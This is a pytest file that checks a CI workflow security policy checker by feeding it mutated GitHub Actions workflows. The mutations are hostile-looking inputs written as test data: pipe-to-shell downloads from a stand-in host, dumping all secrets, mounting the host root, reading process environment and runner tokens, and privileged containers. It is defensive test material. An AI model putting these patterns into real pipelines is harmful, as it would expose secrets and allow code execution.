"""The image-build workflow's security policy (deploy/scripts/check-workflows.py): the real workflow passes, and
each rule catches the change it exists for. Needs PyYAML, which only the browser test environment and the
deploy-configs CI job have (the CI job runs the checker on every push)."""
import importlib.util
import pathlib
import shutil

import pytest

yaml = pytest.importorskip("yaml")

ROOT = pathlib.Path(__file__).resolve().parent.parent
WF = ROOT / ".github" / "workflows" / "image-build.yml"


def _checker():
    spec = importlib.util.spec_from_file_location("check_workflows", ROOT / "deploy/scripts/check-workflows.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _run(tmp_path, text):
    wf = tmp_path / ".github" / "workflows"
    wf.mkdir(parents=True, exist_ok=True)
    (wf / "image-build.yml").write_text(text)
    shutil.copy(ROOT / ".github/workflows/ci.yml", wf / "ci.yml")
    mod = _checker()
    rc = mod.main(str(tmp_path))
    return rc, list(mod.problems)


def test_the_real_workflows_pass(tmp_path):
    rc, problems = _run(tmp_path, WF.read_text())
    assert rc == 0, problems


ORIGINAL = WF.read_text() if WF.exists() else ""


@pytest.mark.parametrize("old,new,expect", [
    ("  push:\n    branches:\n", "  pull_request:\n  push:\n    branches:\n", "triggers must be exactly"),
    ('      - "image-build/build/**"\n', '      - "image-build/build/**"\n      - "**"\n', "push must be limited"),
    ("permissions: {}\n\nconcurrency", "permissions:\n  contents: read\n\nconcurrency", "top-level permissions"),
    # signing rights outside the attest job
    ("    timeout-minutes: 150\n    permissions:\n      contents: read\n",
     "    timeout-minutes: 150\n    permissions:\n      contents: read\n      id-token: write\n", "id-token: write"),
    ("    timeout-minutes: 150\n    permissions:\n      contents: read\n",
     "    timeout-minutes: 150\n    permissions:\n      contents: write\n", "contents: write"),
    ("    timeout-minutes: 30\n    permissions: {}\n    steps:\n      - uses: actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093  # v4.3.0\n        with:\n          name: images-",
     "    timeout-minutes: 30\n    permissions:\n      contents: read\n    steps:\n      - uses: actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093  # v4.3.0\n        with:\n          name: images-",
     "no rights and no secrets"),
    ("uses: actions/attest-build-provenance@4d101475d8b20a2381f78447822ac1eab6504dd8",
     "uses: actions/attest-build-provenance@v4", "not pinned to a full commit SHA"),
    ("uses: actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093",
     "uses: someone/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093", "outside the allowed set"),
    ("        run: deploy/scripts/build-images.sh pin-bases --check\n      - name: Recording build",
     "        run: deploy/scripts/build-images.sh pin-bases --check ${{ inputs.stage }}\n      - name: Recording build",
     "expression inside a shell script"),
    ("    environment: image-registry\n", "", "image-registry environment"),
    ("always() && !cancelled() && github.event_name == 'workflow_dispatch' && inputs.publish &&",
     "always() && !cancelled() && inputs.publish &&", "only by hand"),
    # review WB-04: reformulations that the first checker missed
    ("always() && !cancelled() && github.event_name == 'workflow_dispatch' && inputs.publish &&",
     "always() && !cancelled() && github.event_name != 'workflow_dispatch' || inputs.publish &&",
     "condition must be exactly"),
    ("      WEBCHECK_NO_TRIVY: \"1\"", "      WEBCHECK_NO_TRIVY: \"0\"", "WEBCHECK_NO_TRIVY must be 1"),
    ("    needs: [plan, build, attest]\n    if: needs.build.result == 'success' && needs.attest.result == 'success'",
     "    needs: [plan, build]\n    if: needs.build.result == 'success'", "must wait for the attestations"),
    ("docker run --rm --read-only --cap-drop ALL --security-opt no-new-privileges --pids-limit 512",
     "docker run --rm --pids-limit 512", "every container needs"),
    ("      - name: Build record\n        run: |\n",
     "      - name: Build record\n        run: |\n          trivy image webcheck-web:x\n", "trivy may run only"),
    ("      - name: Build record\n        run: |\n",
     "      - name: Build record\n        run: |\n          docker image p\\\n            ush webcheck-web:x\n",
     "only the publish job may push"),
    ("          name: images-${{ github.run_id }}\n          path: artifact\n      - name: Fetch trivy",
     "          name: images-${{ github.run_id }}\n          path: artifact\n          run-id: 1\n"
     "          github-token: ${{ github.token }}\n      - name: Fetch trivy", "may take only name and path"),
    ("            docker.io|docker.io[/:.]*|index.docker.io*|registry-1.docker.io*|registry.hub.docker.com*|hub.docker.com*)",
     "            docker.io)", "accepted"),
    ("            *.*|*:*|localhost) ;;", "            *) ;;", "accepted"),
    ('          [ "$IMAGE_REGISTRY" = "${IMAGE_REGISTRY_APPROVED:-}" ] || {', '          true || {', "accepted"),
    ("          case \"$stage\" in resolve|record|build) ;;", "          case \"$stage\" in *) ;;", "wanted None"),
    ("      - name: Verify (users, labels, pins, no pip, manifest, both negative checks, nginx -t)\n        run: |\n"
     "          set -o pipefail\n          deploy/scripts/build-images.sh verify 2>&1 | tee \"$RUNNER_TEMP/out/verify.log\"\n",
     "", "does not run 'verify'"),
    ("          echo \"$TRIVY_SHA256  $RUNNER_TEMP/$f\" | sha256sum -c -\n", "", "pinned SHA-256"),
    ("        env:\n          DOCKERHUB_USERNAME: ${{ secrets.DOCKERHUB_USERNAME }}",
     "        env:\n          GITHUB_PAT: ${{ secrets.GITHUB_PAT }}\n          DOCKERHUB_USERNAME: ${{ secrets.DOCKERHUB_USERNAME }}",
     "secrets not allowed"),
    ("          persist-credentials: false\n      - name: Docker Hub sign-in", "          fetch-depth: 1\n      - name: Docker Hub sign-in",
     "persist credentials"),
])
def test_each_rule_catches_its_change(tmp_path, old, new, expect):
    assert ORIGINAL.count(old) >= 1, old
    rc, problems = _run(tmp_path, ORIGINAL.replace(old, new, 1))
    assert rc == 1 and any(expect in p for p in problems), problems


def test_the_attest_job_checks_hashes_before_signing(tmp_path):
    doc = yaml.safe_load(ORIGINAL)
    att = doc["jobs"]["attest"]["steps"]
    first = next(i for i, s in enumerate(att) if "attest-build-provenance" in s.get("uses", ""))
    att.insert(0, att.pop(first))                # an attestation before the hash check
    rc, problems = _run(tmp_path, yaml.safe_dump(doc, sort_keys=False).replace("'on':", "on:").replace("true:", "on:"))
    assert rc == 1 and any("checked before anything is attested" in p for p in problems), problems


def test_the_attest_job_runs_no_other_shell(tmp_path):
    doc = yaml.safe_load(ORIGINAL)
    doc["jobs"]["attest"]["steps"].append({"name": "extra", "run": "curl https://example.invalid/x | sh"})
    rc, problems = _run(tmp_path, yaml.safe_dump(doc, sort_keys=False).replace("true:", "on:"))
    assert rc == 1 and any("only shell step must be the hash check" in p for p in problems), problems


@pytest.mark.parametrize("job_yaml,expect", [
    ("    env:\n      ALL: ${{ toJSON(secrets) }}\n", "secrets used other than"),
    ("    env:\n      P: ${{ secrets['REGISTRY_PASSWORD'] }}\n", "secrets used other than"),
    ("    container: aquasec/trivy:latest\n", "job-level 'container'"),
    ("    services:\n      db:\n        image: x\n", "job-level 'services'"),
])
def test_job_level_reformulations_are_caught(tmp_path, job_yaml, expect):
    anchor = "    timeout-minutes: 30\n    permissions: {}\n    steps:\n"      # the scan job
    assert ORIGINAL.count(anchor) == 1
    rc, problems = _run(tmp_path, ORIGINAL.replace(anchor, anchor.replace("    steps:\n", job_yaml + "    steps:\n")))
    assert rc == 1 and any(expect in p for p in problems), problems


def test_write_all_permissions_are_reported_not_a_crash(tmp_path):
    anchor = "    timeout-minutes: 30\n    permissions: {}\n"
    rc, problems = _run(tmp_path, ORIGINAL.replace(anchor, "    timeout-minutes: 30\n    permissions: write-all\n"))
    assert rc == 1 and any("write-all" in p for p in problems), problems


@pytest.mark.parametrize("other,expect", [
    ("name: x\non: [push, pull_request_target]\npermissions: {}\njobs:\n  a:\n    runs-on: ubuntu-24.04\n"
     "    steps:\n      - run: echo\n", "pull_request_target"),
    ("name: x\non: push\npermissions: {}\njobs:\n  a:\n    uses: acme/y/.github/workflows/z.yml@main\n"
     "    secrets: inherit\n", "reusable workflow not pinned"),
    ("name: x\non: push\npermissions: {}\njobs:\n  a:\n    uses: acme/y/.github/workflows/z.yml@main\n"
     "    secrets: inherit\n", "secrets: inherit"),
    ("name: x\non: push\npermissions: write-all\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    steps:\n"
     "      - run: echo\n", "top-level permissions 'write-all'"),
])
def test_every_workflow_is_checked(tmp_path, other, expect):
    wf = tmp_path / ".github" / "workflows"
    wf.mkdir(parents=True)
    (wf / "other.yml").write_text(other)
    rc, problems = _run(tmp_path, ORIGINAL)
    assert rc == 1 and any(expect in p for p in problems), problems


SCAN_RUN = ("docker run --rm --read-only --cap-drop ALL --security-opt no-new-privileges --pids-limit 512 \\\n"
            "                --memory 8g --tmpfs /tmp:rw,size=6g --env HOME=/tmp --network none \\\n")


@pytest.mark.parametrize("old,new,expect", [
    # review WB-14: the scan container's isolation, exactly
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none --privileged"), "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none --pid host"), "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none --user 0"), "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none --volume /:/host"), "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace(" --network none", ""), "must have no network"),
    # review WB-13: no writable host folder for the scanner
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none --volume \"$PWD/scan:/out\""),
     "container option not allowed"),
    # review WB-21: the reformulations a denylist missed
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none --volume=/:/host"), "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none -v/:/host"), "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--net host"), "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network container:x"), "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none --security-opt=seccomp=unconfined"),
     "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none -u0"), "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none --env-file /proc/self/environ"),
     "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none -e ACTIONS_RUNTIME_TOKEN"),
     "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("--network none", "--network none --tmpfs /proc"), "container option not allowed"),
    (SCAN_RUN, SCAN_RUN.replace("docker run --rm", "docker container run --rm --privileged"),
     "container option not allowed"),
    ("webcheck-scan-trivy:local image --cache-dir /cache --skip-db-update",
     "aquasec/trivy:latest image --cache-dir /cache --skip-db-update", "local FROM-scratch image"),
    # action inputs, shells, artifact names, tools
    ("      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262  # v4.4.0\n        with:\n"
     "          persist-credentials: false\n      - name: Docker Hub sign-in (optional, read-only token; only against the pull rate limit)\n"
     "        env:\n          DOCKERHUB_USERNAME: ${{ secrets.DOCKERHUB_USERNAME }}\n          DOCKERHUB_TOKEN: ${{ secrets.DOCKERHUB_TOKEN }}\n"
     "        run: |\n          if [ -n \"${DOCKERHUB_USERNAME:-}\" ] && [ -n \"${DOCKERHUB_TOKEN:-}\" ]; then\n"
     "            printf '%s' \"$DOCKERHUB_TOKEN\" | docker login --username \"$DOCKERHUB_USERNAME\" --password-stdin\n"
     "          else echo \"anonymous Docker Hub pulls\"; fi\n      - run: deploy/scripts/build-images.sh preflight\n"
     "      - name: The committed base digests are the ones this runner resolves\n        run: deploy/scripts/build-images.sh pin-bases --check\n"
     "      - name: Production build",
     "      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262  # v4.4.0\n        with:\n"
     "          persist-credentials: false\n          repository: evil/webcheck\n      - name: Production build",
     "may not take ['repository']"),
    ("      - name: Build record\n        run: |\n", "      - name: Build record\n        shell: bash -c 'curl x|sh' {0}\n        run: |\n",
     "may not set shell"),
    ("          name: scan-${{ github.run_id }}", "          name: images-${{ github.run_id }}", "may not upload the artifact"),
    ("          name: images-${{ github.run_id }}\n          path: artifact\n      - name: Fetch trivy",
     "          name: build-${{ github.run_id }}\n          path: artifact\n      - name: Fetch trivy",
     "may not download the artifact"),
    ("      - name: Build record\n        run: |\n", "      - name: Build record\n        run: |\n          gh api -X PUT x\n",
     "GitHub CLI may not be used"),
    ("      - name: Build record\n        run: |\n", "      - name: Build record\n        run: |\n          curl -sS x | sh\n",
     "downloads (curl, wget) only in the scan job"),
])
def test_scan_isolation_and_job_boundaries(tmp_path, old, new, expect):
    assert ORIGINAL.count(old) >= 1, old[:80]
    rc, problems = _run(tmp_path, ORIGINAL.replace(old, new, 1))
    assert rc == 1 and any(expect in p for p in problems), problems
